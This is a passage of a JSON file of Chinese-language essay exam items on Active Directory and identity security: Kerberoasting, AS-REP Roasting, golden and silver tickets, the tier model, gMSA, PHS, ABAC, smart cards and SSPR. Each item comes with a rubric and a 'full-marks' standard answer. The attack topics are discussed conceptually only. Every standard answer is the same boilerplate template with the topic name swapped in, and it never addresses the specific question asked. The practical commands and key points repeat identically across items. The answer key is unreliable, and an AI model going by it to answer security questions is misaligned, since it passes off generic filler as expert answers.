          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網域身分安全 (Kerberoasting 攻擊與防護)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網域身分安全 (Kerberoasting 攻擊與防護)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 227,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域身分安全 (AS-REP Roasting 排查)",
      "stem": "資安團隊對 Active Directory 執行弱點掃描時，發現網域內有數個帳號被勾選了「不需要 Kerberos 預先驗證 (DONT_REQ_PREAUTH)」。請說明攻擊者如何利用「AS-REP Roasting」手法對該類帳號發動離線破解、撰寫 PowerShell 指令全面清查全網所有存在此弱點的帳號，並說明立即的合規補強步驟。",
      "keyPoints": [
        "關鍵考點一：針對【網域身分安全 (AS-REP Roasting 排查)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網域身分安全 (AS-REP Roasting 排查) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網域身分安全 (AS-REP Roasting 排查)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網域身分安全 (AS-REP Roasting 排查)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 228,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域特權防禦 (黃金票據與 KRBTGT 重設)",
      "stem": "集保結算所不幸遭受 APT 深度滲透，資安鑑識團隊證實黑客已曾攻陷網域控制站並傾印出全網域核心帳號 KRBTGT 的密碼雜湊，這意味著黑客可能早已製作「黃金票據 (Golden Ticket)」作為隱蔽後門。請說明黃金票據的危害性、為何清除黃金票據時「必須連續重設 KRBTGT 密碼兩次且中間需有時間間隔」、詳細 SOP 流程，以及處置期間對全網使用者登入之衝擊控制。",
      "keyPoints": [
        "關鍵考點一：針對【網域特權防禦 (黃金票據與 KRBTGT 重設)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網域特權防禦 (黃金票據與 KRBTGT 重設) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網域特權防禦 (黃金票據與 KRBTGT 重設)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網域特權防禦 (黃金票據與 KRBTGT 重設)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 229,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域特權防禦 (白銀票據與 PAC 驗證)",
      "stem": "相較於黃金票據，「白銀票據 (Silver Ticket)」在攻擊手法與通訊流向上展現出更高的隱蔽性。請比較黃金票據與白銀票據之差異（偽造目標、所需金鑰、通訊是否經過 KDC）、說明特權屬性憑證（PAC, Privilege Attribute Certificate）的作用，以及企業如何透過啟用 Kerberos PAC 驗證與嚴格加固服務帳號防禦白銀票據。",
      "keyPoints": [
        "關鍵考點一：針對【網域特權防禦 (白銀票據與 PAC 驗證)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網域特權防禦 (白銀票據與 PAC 驗證) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網域特權防禦 (白銀票據與 PAC 驗證)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網域特權防禦 (白銀票據與 PAC 驗證)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 230,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域架構安全 (Tier 模型與管理隔離)",
      "stem": "微軟企業存取模型（Enterprise Access Model，演進自傳統 Active Directory Tier Model：Tier 0, Tier 1, Tier 2）是防範網域特權淪陷的終極架構。請詳細繪製並說明 Tier 0 (控制平臺)、Tier 1 (企業伺服器) 與 Tier 2 (使用者與端點) 的界線劃分、核心原則「嚴禁高權限帳號在低階設備登入 (No Tier-0 on Tier-2)」，以及如何透過專屬特權存取工作站 (PAW) 阻斷憑證竊取鏈。",
      "keyPoints": [
        "關鍵考點一：針對【網域架構安全 (Tier 模型與管理隔離)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網域架構安全 (Tier 模型與管理隔離) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網域架構安全 (Tier 模型與管理隔離)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網域架構安全 (Tier 模型與管理隔離)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 231,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "服務帳號安全 (gMSA 部署)",
      "stem": "說明群組受管理服務帳戶 (gMSA) 在 Windows Server 2022 中的建置前提 (KDS Root Key)、服務安全性優勢與 PowerShell 建置步驟。",
      "keyPoints": [
        "關鍵考點一：針對【服務帳號安全 (gMSA 部署)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 服務帳號安全 (gMSA 部署) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【服務帳號安全 (gMSA 部署)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：服務帳號安全 (gMSA 部署)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 232,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "混合身分管理 (PHS 安全性)",
      "stem": "分析 Microsoft Entra Connect 密碼雜湊同步 (PHS) 架構中，1000次 SHA-256 單向雜湊與外洩憑證偵測之安全防護機制。",
      "keyPoints": [
        "關鍵考點一：針對【混合身分管理 (PHS 安全性)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 混合身分管理 (PHS 安全性) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【混合身分管理 (PHS 安全性)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：混合身分管理 (PHS 安全性)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 233,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "存取控制模型 (ABAC 動態授權)",
      "stem": "探討基於屬性的存取控制 (ABAC) 如何解決傳統 RBAC 角色爆炸難題，並舉例說明在集保機敏文件標籤與存取控制中之動態規則設計。",
      "keyPoints": [
        "關鍵考點一：針對【存取控制模型 (ABAC 動態授權)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 存取控制模型 (ABAC 動態授權) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【存取控制模型 (ABAC 動態授權)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：存取控制模型 (ABAC 動態授權)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 234,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "硬體安全鑑別 (Smart Card / PIV)",
      "stem": "說明實體智慧卡晶片內私鑰之硬體防篡改特性 (Secure Element) 在特權操作防護中之絕對優勢。",
      "keyPoints": [
        "關鍵考點一：針對【硬體安全鑑別 (Smart Card / PIV)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 硬體安全鑑別 (Smart Card / PIV) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【硬體安全鑑別 (Smart Card / PIV)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：硬體安全鑑別 (Smart Card / PIV)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 235,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分治理 (SSPR 釣魚防範)",
      "stem": "探討自助手動重設密碼 (SSPR) 遭遇社交工程竊密之風險，並提出結合條件式存取與雙因子校驗之加固架構。",
      "keyPoints": [
        "關鍵考點一：針對【身分治理 (SSPR 釣魚防範)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 身分治理 (SSPR 釣魚防範) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【身分治理 (SSPR 釣魚防範)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 